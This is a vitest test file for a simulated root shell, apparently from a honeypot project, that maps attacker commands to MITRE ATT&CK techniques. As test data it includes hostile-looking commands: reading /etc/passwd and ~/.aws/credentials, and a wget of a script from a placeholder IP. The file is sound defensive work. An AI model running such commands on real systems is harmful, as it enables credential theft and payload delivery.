import { describe, expect, it } from "vitest";
import { analyzeSession } from "@/lib/decoy-analysis";
import { HOME, runCommand, SUGGESTIONS } from "@/lib/practice-shell";

const out = (input: string, cwd = HOME) => runCommand(input, cwd).output;

describe("practice shell", () => {
  it("answers like a server the visitor is root on", () => {
    expect(out("whoami")).toBe("root");
    expect(out("id")).toContain("uid=0(root)");
    expect(out("cat /etc/passwd")).toContain("root:x:0:0");
    expect(out("ls /etc")).toContain("shadow");
  });

  it("keeps the working directory between commands", () => {
    const { cwd } = runCommand("cd .aws", HOME);
    expect(cwd).toBe("/root/.aws");
    expect(out("cat credentials", cwd)).toBe(out("cat ~/.aws/credentials"));
    expect(runCommand("cd ..", cwd).cwd).toBe(HOME);
    expect(runCommand("cd /../..", cwd).cwd).toBe("/");
    expect(runCommand("cd /nowhere", HOME)).toMatchObject({ cwd: HOME, output: "bash: cd: /nowhere: No such file or directory" });
  });

  it("runs chained commands in order and stops a && chain after a failure", () => {
    expect(out("whoami; pwd")).toBe("root\n/root");
    expect(out("cd /tmp && pwd")).toBe("/tmp");
    expect(out("cat missing && whoami")).toBe("cat: missing: No such file or directory");
    expect(out("cat missing; whoami")).toBe("cat: missing: No such file or directory\nroot");
  });

  it("pretends to download without a working address", () => {
    expect(out("wget http://198.51.100.9/x.sh")).toContain("'x.sh' saved");
    expect(out("curl")).toContain("try 'curl --help'");
  });

  it("reports unknown commands, including names that exist on every object", () => {
    for (const name of ["nmap", "constructor", "__proto__", "toString"]) {
      expect(out(name)).toBe(`bash: ${name}: command not found`);
    }
    expect(out("cat constructor")).toBe("cat: constructor: No such file or directory");
  });

  it("clears the screen and ends the session on request", () => {
    expect(runCommand("clear", HOME).clear).toBe(true);
    expect(runCommand("exit", HOME).exit).toBe(true);
    expect(runCommand("   ", HOME).output).toBe("");
  });

  it("only suggests commands that the shell answers and the real rules recognise", () => {
    const expected = { "whoami": "T1033", "cat ~/.aws/credentials": "T1552.001", "wget http://198.51.100.9/x.sh": "T1105" };
    expect(SUGGESTIONS).toEqual(Object.keys(expected));
    for (const [input, technique] of Object.entries(expected)) {
      expect(out(input)).not.toMatch(/not found|No such file/);
      const { techniques } = analyzeSession("203.0.113.7", [{ kind: "command", data: { input } }]);
      expect(techniques.map((t) => t.id)).toContain(technique);
    }
  });
});
